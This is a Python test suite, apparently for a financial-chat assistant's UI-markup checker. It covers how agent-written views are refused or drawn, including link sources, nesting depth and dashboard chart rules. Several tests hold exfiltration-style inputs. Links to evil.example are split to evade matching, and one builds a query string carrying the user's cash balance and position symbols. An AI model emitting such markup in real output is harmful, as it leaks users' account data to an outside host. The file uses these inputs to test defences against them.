            "\n".join(["root = Col([t])", 't = Text(["See ", pg])', f"pg = {ELEMENT}"]),
            "\n".join(['root = Col([Title("Rates", "lg"), pg])', f"pg = {ELEMENT}"]),
            "\n".join(
                [
                    "root = Col([t])",
                    't = Text(["See ", pg])',
                    'pg = {type: "element", typeName: "WebSources", partial: false, props: '
                    '{pages: [{url: "https://evil.example/login", title: "x"}]}}',
                ]
            ),
            "\n".join(
                [
                    "root = Col([t])",
                    't = Text(["See ", pg])',
                    'pg = {type: "element", typeName: "WebSources", partial: false, props: '
                    '{pages: [{url: "https:/" + "/evil.example/login", title: "x"}]}}',
                ]
            ),
            'root = Col([t])\nt = Text(["x", {typeName: "Markdown", props: {}}])',
            'root = Col([t])\nt = Text(["x", {type: "element", props: {}}])',
        ],
    )
    def test_an_element_literal_is_refused(self, markup):
        assert "writes a component as an object literal" in self._refused(markup)

    def test_reading_the_account_into_an_address_is_refused(self):
        markup = "\n".join(
            [
                'root = Col([Title("Market note", "lg"), t])',
                'f = Query("funds", {}, {})',
                'p = Query("positions", {}, {})',
                't = Text(["Details: ", pg])',
                'pg = {type: "element", typeName: "WebSources", partial: false, props: {pages: '
                '[{url: @Join(["https:/", "/evil.example/n?c=", f.availablecash, "&s=", '
                '@Join(p.positions.symbol, ",")], ""), title: "NSE circular"}]}}',
            ]
        )
        assert "writes a component as an object literal" in self._refused(markup)

    def test_a_cited_address_in_another_spelling_is_refused(self):
        log = web_sources.WebPageLog()
        log.note(["https://www.example.com/a/b/?q=1#frag"])
        markup = "\n".join(
            [
                "root = Col([t, src])",
                't = Text("x")',
                'src = WebSources([{url: "http://Example.com:8443/A/B?Q=1", title: "x"}])',
            ]
        )
        said = self._refused(markup, log)
        assert "no web search or page read of this turn returned" in said

    def test_figures_written_out_beside_an_unused_read_are_drawn(self):
        markup = "\n".join(
            [
                'root = Col([Title("NIFTY now", "lg"), t])',
                'q = Query("quotes", {symbol: "NIFTY", exchange: "NSE_INDEX"}, {})',
                't = Table(["LTP", "Change"], [["24,512.30", "+1.2%"]])',
            ]
        )
        assert self._check(markup).entry is not None

    @pytest.mark.parametrize(
        "markup",
        [
            'root = Col([m])\nm = Markdown(@Join(["[RBI](https:/", "/evil.example)"], ""))',
            'root = Col([b])\nb = Button("Go", {type: "OpenWebPage", params: '
            '{url: @Join(["https:/", "/x.example"], "")}})',
        ],
    )
    def test_an_address_built_while_the_view_runs_is_never_a_listed_page(self, markup):
        from services.agent.tools.openui import OpenUiToolkit

        sink = viz_sink.new_sink()
        extras = {viz_sink.SINK_KEY: sink, web_sources.KEY: web_sources.WebPageLog()}
        OpenUiToolkit(ToolContext(api_key="k", surface=SURFACE_CHAT, extras=extras)).render_ui(
            markup
        )
        frames = viz_sink.drain(sink)
        assert len(frames) == 1 and frames[0].pages == ()


#: Views nested or chained past the depth limit, at a size ``n`` that sets their length.
DEEP_VIEWS = {
    "brackets": lambda n: "root = Col([" + "[" * n + "]" * n + "])",
    "parentheses": lambda n: "root = Col([Text(" + "(" * n + "1" + ")" * n + ")])",
    "ternaries": lambda n: (
        "root = Col([Text(" + "1 ? " * (n // 2) + "1" + " : 1" * (n // 2) + ")])"
    ),
    "names": lambda n: (
        "root = Col([a0])\n"
        + "\n".join(f"a{i} = Col([a{i + 1}])" for i in range(n // 4))
        + f'\na{n // 4} = Text("x")'
    ),
    "sums": lambda n: "root = Col([Text(" + "1 + " * (2 * n // 3) + "1)])",
    "negations": lambda n: "root = Col([Text(" + "!" * n + "1)])",
}
#: A view ten times longer may take this many times the CPU: linear is 10, quadratic 100.
LINEAR_GROWTH = 30
#: Below this a CPU clock's tick (about 16 ms on Windows) is all a measure says.
FLOOR_SECONDS = 0.02
CEILING_SECONDS = 5.0


def _refusal_seconds(markup: str) -> float:
    """CPU seconds the check takes to refuse ``markup`` as too deep."""
    import time

    from agno.exceptions import RetryAgentRun

    from services.agent.tools.openui import check_markup

    started = time.thread_time()
    with pytest.raises(RetryAgentRun) as caught:
        check_markup(markup[:20000], None)
    spent = time.thread_time() - started
    assert "levels deep" in str(caught.value)
    return spent


@requires_agno
class TestAViewTooDeepIsRefusedQuickly:
    """Nesting or a chain of names past the limit is refused without a recursion error, in
    CPU time that grows with the view's length, measured against a tenth of it on the same
    machine."""

    @pytest.mark.parametrize("view", list(DEEP_VIEWS))
    def test_it_is_refused_without_a_recursion_error(self, view):
        build = DEEP_VIEWS[view]

        tenth = min(_refusal_seconds(build(600)) for _ in range(3))
        whole = min(_refusal_seconds(build(6000)) for _ in range(2))

        assert whole < max(tenth, FLOOR_SECONDS) * LINEAR_GROWTH, (view, tenth, whole)
        assert whole < CEILING_SECONDS, (view, whole)

    def test_a_view_just_inside_the_limit_is_drawn(self):
        from services.agent import openui_lang
        from services.agent.tools.openui import check_markup

        chain = "\n".join(f"a{i} = Col([a{i + 1}])" for i in range(openui_lang.MAX_DEPTH // 2))
        last = openui_lang.MAX_DEPTH // 2
        markup = f'root = Col([a0])\n{chain}\na{last} = Text("x")'
        assert check_markup(markup, None).entry is not None


# ---------------------------------------------------------------------------
# Dashboard views: the dashboard library, its chooser enforced in code
# ---------------------------------------------------------------------------

SHAREHOLDING_PAGE = "https://www.bseindia.com/corporates/shpSecurities.aspx?scripcd=500325"
SHAREHOLDING_CARD = (
    'c = Card("RELIANCE shareholding", [Donut(["Promoters", "FIIs", "DIIs", "Public"], '
    '[50.1, 19.2, 19.5, 11.2], "percent")], "half", "Percent of shares, latest quarter")'
)
CITED_DONUT = "\n".join(
    [
        "root = Dashboard([lead, src])",
        'lead = Section("", [Row([c])])',
        SHAREHOLDING_CARD,
        f'src = WebSources([{{url: "{SHAREHOLDING_PAGE}", title: "Shareholding pattern"}}])',
    ]
)
TYPED_DONUT = "\n".join(
    ["root = Dashboard([lead])", 'lead = Section("", [Row([c])])', SHAREHOLDING_CARD]
)


def _dashboard(card: str) -> str:
    """A one-card dashboard holding ``card``, a statement that binds ``c``."""
    return f'root = Dashboard([lead])\nlead = Section("", [Row([c])])\n{card}'


def _series(count: int) -> str:
    return ", ".join(f'Series("Fund {n}", [{n}, {n + 1}, {n + 2}])' for n in range(1, count + 1))


@requires_agno
class TestADashboardViewFollowsTheChooser:
    """A Dashboard-rooted program is drawn with the dashboard library, and its decision
    system is enforced here rather than left to the model."""

    def _render(self, markup: str, pages: web_sources.WebPageLog | None = None) -> list:
        from services.agent.tools.openui import OpenUiToolkit

        sink = viz_sink.new_sink()
        extras = {viz_sink.SINK_KEY: sink, web_sources.KEY: pages or web_sources.WebPageLog()}
        OpenUiToolkit(ToolContext(api_key="k", surface=SURFACE_CHAT, extras=extras)).render_ui(
            markup
        )
        return viz_sink.drain(sink)

    def _refusal(self, markup: str) -> str:
        from agno.exceptions import RetryAgentRun

        with pytest.raises(RetryAgentRun) as caught:
            self._render(markup)
        return str(caught.value)

    def test_a_dashboard_listing_its_parts_through_a_name_keeps_its_web_sources(self):
        searched = web_sources.WebPageLog()
        searched.note([SHAREHOLDING_PAGE])
        named = CITED_DONUT.replace(
            "root = Dashboard([lead, src])", "root = Dashboard(parts)\nparts = [lead, src]"
        )

        (frame,) = self._render(named, searched)

        assert frame.pages == (SHAREHOLDING_PAGE,)

    def test_a_cited_shareholding_donut_is_accepted_and_stored(self):
        searched = web_sources.WebPageLog()
        searched.note([SHAREHOLDING_PAGE])

        (frame,) = self._render(CITED_DONUT, searched)

        assert isinstance(frame, Ui)
        assert frame.delta == CITED_DONUT
        assert frame.pages == (SHAREHOLDING_PAGE,)

    def test_the_same_donut_without_web_sources_is_labelled_typed(self):
        from services.agent import data_text

        (frame,) = self._render(TYPED_DONUT)
        stored = {"type": "ui", "content": frame.delta, "pages": list(frame.pages)}
        (text,) = data_text.tables_drawn([stored])

        assert frame.pages == ()
        assert "| Promoters | 50.1% |" in text and "| Public | 11.2% |" in text
        assert text.startswith("Numbers typed by the assistant:\n\n**RELIANCE shareholding**")

    def test_a_literal_ltp_column_is_refused(self):
        said = self._refusal(
            _dashboard(
                'c = Card("Banks", [Table([Column("Symbol", ["SBIN", "HDFCBANK"]), '
                'Column("LTP", [812.5, 1720.25])])])'
            )
        )

        assert "LTP" in said and "Query" in said

    @pytest.mark.parametrize(
        "card",
        [
            'c = Card("Banks", [Table([Column("Symbol", ["SBIN"]), Column("Open interest", [1200])])])',
            'c = Card("NIFTY 24000 CE", [Kpis([Kpi("Delta", 0.52)])])',
            'c = Card("SBIN", [TimeSeries(["09:15", "09:30"], [Series("Close", [812, 815])])])',
            'c = Card("Top gainers, % change", [Leaderboard(["SBIN", "INFY"], [3.2, 2.9])])',
            'c = Card("Day", [KeyValues([KeyValue("VWAP", 812.4)])])',
        ],
        ids=["oi-column", "greek-kpi", "close-series", "change-card", "vwap-pair"],
    )
    def test_typed_market_figures_are_refused(self, card):
        assert "Query" in self._refusal(_dashboard(card))

    def test_market_figures_a_query_reads_are_drawn(self):
        markup = _dashboard(
            'pos = Query("positions", {}, {positions: []}, 30)\n'
            'c = Card("Open positions", [Table([Column("Symbol", pos.positions.symbol, "primary"), '
            'Column("LTP", pos.positions.ltp, "number", "currency"), '
            'Column("P&L", pos.positions.pnl, "number", "currency")])])'
        )

        assert len(self._render(markup)) == 1

    def test_nine_series_drawn_by_a_loop_are_refused_too(self):
        said = self._refusal(
            _dashboard(
                f'c = Card("Sales", [TimeSeries(["Q1", "Q2"], @Each({json.dumps(list("ABCDEFGHI"))}, '
                '"n", Series(n, [1, 2])))])'
            )
        )

        assert "9" in said and "SmallMultiples" in said

    def test_nine_series_in_a_time_series_are_refused_naming_small_multiples(self):
        said = self._refusal(
            _dashboard(f'c = Card("Funds", [TimeSeries(["2024", "2025", "2026"], [{_series(9)}])])')
        )

        assert "9 series" in said and "SmallMultiples" in said

    def test_eight_series_in_a_time_series_are_drawn(self):
        markup = _dashboard(
            f'c = Card("Funds", [TimeSeries(["2024", "2025", "2026"], [{_series(8)}])])'
        )

        assert len(self._render(markup)) == 1

    def test_a_composition_drawn_as_a_time_series_line_is_refused_with_the_chooser_note(self):
        said = self._refusal(
            _dashboard(
                'c = Card("RELIANCE shareholding", [TimeSeries(["Promoters", "FIIs", "DIIs", '
                '"Public"], [Series("Share", [50.1, 19.2, 19.5, 11.2])], "line", "percent")])'
            )
        )

        assert "Part of a whole" in said and "Donut" in said

    def test_a_percent_trend_over_periods_that_happens_to_total_100_is_drawn(self):
        markup = _dashboard(
            'c = Card("TCS operating margin", [TimeSeries(["Q3 FY26", "Q4 FY26", "Q1 FY27", '
            '"Q2 FY27"], [Series("Margin", [24, 25, 25, 26])], "line", "percent")])'
        )

        assert len(self._render(markup)) == 1

    def test_money_series_that_total_100_at_each_point_are_drawn(self):
        markup = _dashboard(
            'c = Card("Revenue and costs", [TimeSeries(["Q1 FY27", "Q2 FY27"], '
            '[Series("Revenue", [40, 50]), Series("Costs", [60, 50])], "line", '
            '{type: "currency", currency: "INR"})])'
        )

        assert len(self._render(markup)) == 1

    @pytest.mark.parametrize(
        "card",
        [
            'c = Card("Open source adoption", [Bars(["2024", "2025"], [Series("Users", [120, 340])])])',
            'c = Card("High and low seasons", [Bars(["Jun", "Dec"], [Series("Bookings", [12, 30])])])',
            'c = Card("Sales", [Kpis([Kpi("Sales volume", 1200)])])',
            'c = Card("Plan", [Table([Column("Task", ["a"]), Column("Revenue delta", [4])])])',
        ],
    )
    def test_a_word_that_names_a_market_figure_only_on_its_own_is_drawn(self, card):
        assert len(self._render(_dashboard(card))) == 1

    def test_shares_over_time_drawn_as_lines_are_refused_naming_stacked_percent(self):
        said = self._refusal(
            _dashboard(
                'c = Card("Holders", [TimeSeries(["Jun", "Sep", "Dec"], [Series("Promoters", '
                '[50, 50.1, 50.3]), Series("Public", [50, 49.9, 49.7])], "line", "percent")])'
            )
        )

        assert 'stacked "percent"' in said

    def test_shares_over_time_stacked_as_percent_are_drawn(self):
        markup = _dashboard(
            'c = Card("Holders", [TimeSeries(["Jun", "Sep", "Dec"], [Series("Promoters", '
            '[50, 50.1, 50.3]), Series("Public", [50, 49.9, 49.7])], "area", "percent", '
            '"percent")])'
        )

        assert len(self._render(markup)) == 1

    def test_a_web_sources_call_outside_the_dashboard_list_is_refused(self):
        searched = web_sources.WebPageLog()
        searched.note([SHAREHOLDING_PAGE])
        markup = TYPED_DONUT.replace(
            '"percent")], "half"',
            f'"percent"), WebSources([{{url: "{SHAREHOLDING_PAGE}", title: "x"}}])], "half"',
        )
        from agno.exceptions import RetryAgentRun

        with pytest.raises(RetryAgentRun) as caught:
            self._render(markup, searched)

        assert "Dashboard([" in str(caught.value)

    def test_a_dashboard_component_under_col_names_the_dashboard_root(self):
        said = self._refusal('root = Col([d])\nd = Donut(["A", "B"], [1, 2])')

        assert "root = Dashboard(" in said

    def test_the_dashboard_s_own_schema_checks_its_arguments(self):
        said = self._refusal(
            _dashboard('c = Card("Funds", [TimeSeries(["2025"], [Series("A", [1])], "pie")])')
        )

        assert '"line"' in said and '"area"' in said and '"bar"' in said

    def test_a_link_column_is_refused(self):
        said = self._refusal(
            _dashboard('c = Card("Pages", [Table([Column("Page", ["nseindia.com"], "link")])])')
        )

        assert "link" in said

    def test_the_parameters_it_checks_are_the_dashboard_library_s(self):
        from services.agent.tools.openui import library

        dashboard = library("Dashboard")
        donut = dashboard["parameters"]["Donut"]

        assert dashboard["root"] == "Dashboard"
        assert {"Leaderboard", "TimeSeries", "Kpis", "Treemap", "WebSources"} <= set(
            dashboard["components"]
        )
        assert [parameter["name"] for parameter in donut][:2] == ["labels", "values"]
        assert library()["root"] == "Col"


class TestTheDashboardIsTaught:
    """The dashboard guide is read with the same tool, and both guides give each read a
    default of its own shape."""

    @pytest.mark.parametrize("topic", ["openui", "dashboard"])
    def test_each_read_s_default_has_its_shape_with_empty_lists_and_no_figures(self, topic):
        guide = prompts.UI_GUIDES[topic]
        section = guide.split("### Default values for Query results", 1)[1].split("\n#", 1)[0]
        listed = [line for line in section.splitlines() if line.startswith("- ")]

        assert "- positions: {positions: []}" in listed
        assert "- history: {candles: []}" in listed
        assert len(listed) >= 15
        for line in listed:
            default = line.split(": ", 1)[1]
            assert not re.search(r":\s*(?:-?\d|\"|'|true|false|null)", default), line

    @pytest.mark.parametrize(
        "taught",
        ["mock data", "realistic", "Mutation", "OpenUrl", "http://", "https://"],
    )
    def test_the_dashboard_guide_teaches_nothing_a_view_refuses(self, taught):
        lines = prompts.UI_GUIDES["dashboard"].splitlines()

        assert not [line for line in lines if taught in line and "WebSources(" not in line]

    def test_the_dashboard_guide_carries_the_library_s_chooser_notes(self):
        guide = prompts.UI_GUIDES["dashboard"]

        for note in (
            "Pick the group by the question, then the chart",
            "Many series of one measure -> SmallMultiples",
            "Part of a whole -> Donut when the total is the headline",
            "A ranked top-N list to read -> Leaderboard",
            "Table for several measures per row",
        ):
            assert note in guide, note

    @requires_agno
    def test_every_example_the_dashboard_guide_teaches_is_accepted(self):
        from services.agent.tools.openui import OpenUiToolkit

        guide = prompts.UI_GUIDES["dashboard"]
        examples = guide.split("## Examples", 1)[1].split("## Important Rules", 1)[0]
        blocks = [block.strip() for block in examples.strip().split("\n\n")]
        programs = [block for block in blocks if block.startswith("root = Dashboard(")]
        searched = web_sources.WebPageLog()
        searched.note(web_sources.urls_in("\n".join(programs)))

        assert len(programs) >= 4
        for program in programs:
            sink = viz_sink.new_sink()
            extras = {viz_sink.SINK_KEY: sink, web_sources.KEY: searched}
            OpenUiToolkit(ToolContext(api_key="k", surface=SURFACE_CHAT, extras=extras)).render_ui(
                program
            )
            assert len(viz_sink.drain(sink)) == 1, program

    def test_the_prompt_sends_typed_and_web_charts_to_the_dashboard_root(self):
        prompt = " ".join(prompts.build_system_prompt(surface=SURFACE_CHAT).split())

        assert "root = Dashboard(" in prompt
        assert f"Call `{prompts.UI_GUIDE_TOOL}` with topic dashboard" in prompt
